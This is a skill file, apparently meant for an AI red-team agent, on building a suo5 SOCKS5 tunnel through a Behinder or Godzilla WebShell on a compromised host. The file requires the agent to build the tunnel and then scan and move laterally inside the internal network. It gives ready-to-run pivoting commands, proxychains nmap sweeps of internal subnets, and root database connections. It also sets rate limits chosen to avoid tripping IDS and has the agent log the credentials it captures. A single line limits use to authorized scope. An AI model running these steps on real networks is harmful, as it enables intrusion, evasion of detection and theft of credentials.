---
name: suo5-tunnel
description: Build a SOCKS5 tunnel over a WebShell/HTTP channel with suo5 and proxy internal-network traffic out (the core internal-pivot tool)
whenToUse: When one machine is already owned (WebShell/RCE) and the internal network needs scanning and lateral movement
role: internal
enabled: true
---

# suo5 internal tunnel

> **This is the only standard channel into the internal network**: after obtaining a WebShell/RCE you **must** build a
> socks5 tunnel with suo5 first, register it in the store (`tunnel_add` kind=suo5) and verify with `session_check` that it
> really passes traffic; only then do internal mapping and lateral movement. **Without a tunnel, do not hand-roll internal
> probes** — hand-rolled probes are slow and easily kill the entry point.
> The tunnel entry WebShell must be a Behinder or Godzilla shell (see the `webshell-toolkit` skill), or the user cannot reuse it.

Binary: `$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64` (v2.2.0, static Go, no dependencies)

## Build the tunnel
```bash
SUO5=$DSH_HOME/redteam/toolkit/suo5/suo5-linux-amd64

# 1) use the WebShell as the tunnel endpoint (HTTP type)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 -m socks5

# 2) when authentication is needed
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:1080 --auth user:pass

# 3) HTTP proxy only (some tools support only an http proxy)
$SUO5 -t "https://target.example.com/upload/x.jsp" -l 127.0.0.1:8081 -m http
```
Flag cheat sheet: `-t` target shell URL, `-l` local listener, `-m socks5|http`, `--auth user:pass`, `-r` reconnect interval, `--debug` to watch traffic.

## Work through the tunnel
```bash
# curl over socks5
curl -s --socks5 127.0.0.1:1080 http://10.0.0.5:8080/ -I

# nmap must use -sT (full connect) + proxychains, or --proxies directly (newer builds)
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,3306,6379,8080 10.0.0.0/24 -oN runs/internal-nmap.txt

# databases / middleware
proxychains4 -q redis-cli -h 10.0.0.6 -p 6379 info
proxychains4 -q mysql -h 10.0.0.7 -u root -p --connect-timeout=5

# browser / API testing over the tunnel
curl -s --socks5 127.0.0.1:1080 "http://10.0.0.8:8080/api/user/1" -H "Cookie: JSESSIONID=..."
```

## Internal scanning rhythm (avoid alerts)
- Start with `/24` liveness discovery (`nmap -sn` over the tunnel or ICMP), then common ports on the live hosts.
- Drop the rate to `-T2 --max-rate 50` to avoid tripping IDS.
- `asset_add` every newly found asset (it builds the /24 segment automatically), marked `provenance="active"`, `tool="suo5+nmap"`.

## Recording
- **Register it the moment it works (mandatory)**: `tunnel_add` (`kind=suo5`, `listen=127.0.0.1:1080`, `entry=<WebShell URL>`, `reach=reachable segments`, `command=the full start command`), with `webshell_id` pointing at the matching WebShell record; then `session_check` measures connectivity and you only continue once status=active.
- Record the tunnel itself with `chain_add` (stage=pivot; detail states the tunnel endpoint and local port).
- Record every internal asset, every successful login and every credential separately (asset/access/credential).
- When the tunnel dies, mark it down with `tunnel_update`; never leave a tunnel that "looks alive but passes nothing" for the next role to fall through.

## Cautions
- Clean up the tunnel endpoint file when done, restoring the target to its original state.
- Free public proxies are unsuitable for carrying a tunnel; suo5 goes through the target's own WebShell and needs no extra proxy.
- Use only inside the authorized scope.
